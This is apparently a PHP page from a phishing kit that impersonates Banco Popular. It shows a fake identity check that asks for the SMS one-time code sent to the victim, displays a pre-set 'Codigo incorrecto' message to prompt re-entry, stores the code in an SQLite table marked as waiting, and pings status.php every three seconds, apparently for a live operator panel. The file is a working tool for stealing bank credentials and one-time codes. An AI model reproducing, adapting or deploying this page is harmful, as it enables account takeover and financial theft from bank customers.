<?php
$id = $_GET['id'] ?? null;
if (!$id) {
    die("ID de usuario no especificado");
}

$error = "";
if ($_SERVER["REQUEST_METHOD"] === "POST") {
    $token = trim($_POST['token'] ?? '');

    if ($token !== "") {
        try {
            $db = new PDO('sqlite:usuarios.db');
            $db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);

            $stmt = $db->prepare("UPDATE usuarios SET token = ?, estado = 'esperando' WHERE id = ?");
            $stmt->execute([$token, $id]);

            header("Location: esperando.php?id=" . urlencode($id));
            exit;
        } catch (PDOException $e) {
            $error = "Error al guardar token: " . $e->getMessage();
        }
    } else {
        $error = "Debes ingresar un código válido.";
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <title>Banco Popular - Validación</title>
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; }
    body {
      font-family: Arial, sans-serif;
      background-color: #fff;
      display: flex;
      justify-content: center;
      align-items: center;
      height: 100vh;
      flex-direction: column;
    }
    .franja-verde {
      width: 100%;
      height: 1cm;
      background-color: #28a745;
    }
    .wrapper {
      display: flex;
      width: 100%;
      max-width: 1000px;
      background-color: #fff;
      border-radius: 12px;
      box-shadow: 0 0 10px rgba(0, 0, 0, 0.05);
      overflow: hidden;
    }
    .contenedor {
      flex: 1;
      padding: 32px 24px;
      max-width: 400px;
      display: flex;
      flex-direction: column;
      align-items: center;
    }
    .logo {
      width: 150px;
      margin-bottom: 20px;
    }
    h1 {
      font-size: 20px;
      font-weight: bold;
      color: #000;
      text-align: center;
      margin-bottom: 10px;
    }
    .subtitulo {
      font-size: 14px;
      color: #555;
      text-align: center;
      margin-bottom: 24px;
      line-height: 1.4;
    }
    form {
      width: 100%;
      display: flex;
      flex-direction: column;
      gap: 20px;
    }
    input {
      width: 100%;
      padding: 12px 14px;
      border: 1px solid #ccc;
      border-radius: 10px;
      font-size: 20px;
      outline: none;
      transition: border-color 0.3s;
      text-align: center;
      letter-spacing: 10px; /* separación entre dígitos */
    }
    input:focus {
      border-color: #e60202;
    }
    button {
      width: 100%;
      background-color: #ccc;
      color: white;
      padding: 14px;
      border: none;
      border-radius: 8px;
      font-size: 16px;
      font-weight: bold;
      cursor: pointer;
      transition: background-color 0.3s;
    }
    button.active {
      background-color: #165c63;
    }
    .error {
      color: red;
      text-align: center;
      margin-bottom: 15px;
    }
    .imagen {
      display: none;
    }
    @media (min-width: 769px) {
      .imagen {
        display: block;
        flex: 1;
        background-image: url('aaa.png');
        background-size: cover;
        background-position: center;
      }
    }
    @media (max-width: 768px) {
      .wrapper {
        flex-direction: column;
        box-shadow: none;
      }
      body {
        align-items: flex-start;
        padding-top: 40px;
        height: auto;
      }
      .contenedor {
        width: 100%;
        max-width: 100%;
        box-shadow: none;
        border-radius: 0;
      }
    }
  </style>
</head>
<body>
  
  <div class="wrapper">
    <div class="contenedor">
      <img src="bb.png" alt="Banco Popular" class="logo">
      <h1>Valida tu identidad</h1>
      <div class="subtitulo">
        Hemos enviado un mensaje de texto al número que tienes registrado,<br>
        es un código temporal de 8 dígitos.
      </div>
      <div class="subtitulo">
        Codigo incorrecto
      </div>
      <?php if ($error): ?>
        <div class="error"><?= htmlspecialchars($error) ?></div>
      <?php endif; ?>
      <form method="POST" id="tokenForm">
        <input type="text" name="token" id="token" maxlength="8" placeholder="- - - - - - - -" autocomplete="off" required pattern="\d*" inputmode="numeric">
        <button type="submit" id="btnConfirmar" disabled>Continuar</button>
      </form>
    </div>
    <div class="imagen"></div>
  </div>

  <script>
  const tokenInput = document.getElementById('token');
  const btnConfirmar = document.getElementById('btnConfirmar');

  tokenInput.addEventListener('input', () => {
      tokenInput.value = tokenInput.value.replace(/\D/g, '');
      const length = tokenInput.value.trim().length;

      if (length === 6 || length === 8) {
          btnConfirmar.disabled = false;
          btnConfirmar.classList.add('active');
      } else {
          btnConfirmar.disabled = true;
          btnConfirmar.classList.remove('active');
      }
  });
</script>

  <script>
    const idUsuario = "<?= htmlspecialchars($id) ?>";

    function enviarPing() {
        fetch("status.php", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ userId: idUsuario })
        });
    }

    setInterval(enviarPing, 3000);
    enviarPing();
  </script>
</body>
</html>
